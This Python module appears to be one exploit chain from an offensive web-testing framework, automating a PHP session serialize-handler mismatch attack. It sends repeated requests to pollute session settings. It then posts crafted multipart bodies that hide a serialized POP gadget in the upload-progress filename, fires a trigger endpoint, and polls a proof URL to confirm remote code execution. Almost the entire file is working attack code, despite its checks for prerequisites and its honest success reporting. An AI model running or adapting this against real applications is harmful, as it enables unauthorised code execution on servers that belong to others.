from __future__ import annotations

import time
import uuid
from typing import Any

from .base import BaseChain, ChainContext, ChainResult


class HandlerMismatchChain(BaseChain):
    name = "handler-mismatch"
    required_action = "exploit"
    description = "session.serialize_handler mismatch injection via upload_progress filename + POP __destruct gadget"
    prerequisites = [
        "PHP-FPM or persistent worker SAPI where serializer settings leak across requests",
        "endpoint setting session.serialize_handler to php_serialize/php_binary (or .user.ini) and trigger endpoint using php handler",
        "target application POP gadget class with exploitable __destruct/unserialize path (operator must supply gadget)",
        "operator-supplied HTTP-reachable proof URL containing nonce marker for verification",
    ]
    lab_verified = False
    notes = ("Never uses fictional 'Evil' classes or blind success claims. Refuses to run without a real gadget and "
             "proof_url, and marks CONFIRMED only when expect_marker is retrieved over HTTP.")

    def _execute_impl(self, *, url: str,
                      context: ChainContext, gadget: str = "",
                      proof_url: str = "", expect_marker: str = "",
                      pollute_url: str = "", upload_url: str = "",
                      trigger_url: str = "", pollute_attempts: int = 10,
                      inject_attempts: int = 20, verify_polls: int = 4,
                      delay_s: float = 0.5, **_: Any) -> ChainResult:
        if not gadget.strip() or not proof_url.strip():
            return ChainResult(
                chain=self.name, target=url, status="PREREQ_NOT_MET", rce_confirmed=False,
                command=None, proof="",
                details=("handler-mismatch requires BOTH --gadget (target-specific serialized POP payload; may include "
                         "{nonce} placeholder) AND --proof-url (HTTP URL that exposes the execution marker). "
                         "Nothing was sent - refusing blind unverified exploitation."),
            )

        nonce = uuid.uuid4().hex[:16]
        marker = (expect_marker or "{nonce}").replace("{nonce}", nonce)
        rendered_gadget = gadget.replace("{nonce}", nonce)
        if len(rendered_gadget) > 1500:
            return ChainResult(
                chain=self.name, target=url, status="PREREQ_NOT_MET", rce_confirmed=False,
                command=None, proof="", details="Serialized gadget too long for multipart filename (>1500 chars).")

        pollute_url = pollute_url or ""
        upload_target = upload_url or url
        trigger_target = trigger_url or url

        if pollute_url:
            for _ in range(max(1, min(pollute_attempts, 50))):
                context.request("GET", pollute_url)

        escaped = rendered_gadget.replace('"', '\"')
        filename = f"x|{escaped}"
        boundary = "JLFMC" + uuid.uuid4().hex[:10]
        sent_ok = 0
        for i in range(max(1, min(inject_attempts, 100))):
            sid = "jlf" + uuid.uuid4().hex[:23]
            body = (
                f"--{boundary}\r\nContent-Disposition: form-data; name=\"PHPSESSID\"\r\n\r\n{sid}\r\n"
                f"--{boundary}\r\nContent-Disposition: form-data; name=\"PHP_SESSION_UPLOAD_PROGRESS\"\r\n\r\nx\r\n"
                f"--{boundary}\r\nContent-Disposition: form-data; name=\"f\"; filename=\"{filename}\"\r\n\r\nZ\r\n"
                f"--{boundary}--\r\n").encode("latin-1")
            r = context.request("POST", upload_target, body=body,
                                headers={"Content-Type": f"multipart/form-data; boundary={boundary}",
                                         "Cookie": f"PHPSESSID={sid}"})
            if r.status == 200:
                sent_ok += 1

        time.sleep(max(0.0, min(delay_s, 3.0)))
        for _ in range(4):
            context.request("GET", trigger_target)

        proof_seen = False
        for _ in range(max(1, min(verify_polls, 10))):
            pr = context.request("GET", proof_url)
            if pr.status == 200 and marker.encode() in pr.body:
                proof_seen = True
                break
            time.sleep(0.4)

        return ChainResult(
            chain=self.name, target=url,
            status="CONFIRMED" if proof_seen else "UNVERIFIED",
            rce_confirmed=proof_seen,
            command=None,
            proof=marker if proof_seen else "",
            details=("Gadget execution marker verified via HTTP proof_url."
                     if proof_seen else
                     f"Trigger sequence sent (upload HTTP 200 count={sent_ok}) but marker {marker!r} was NOT observed at proof_url. "
                     "Status is UNVERIFIED/failed, never assumed RCE."),
            attempts=inject_attempts,
            cleanup={"attempted": False, "verified_removed": None,
                     "note": "session entries written via upload_progress; remove gadget proof file manually if target PoP writes a file"},
        )
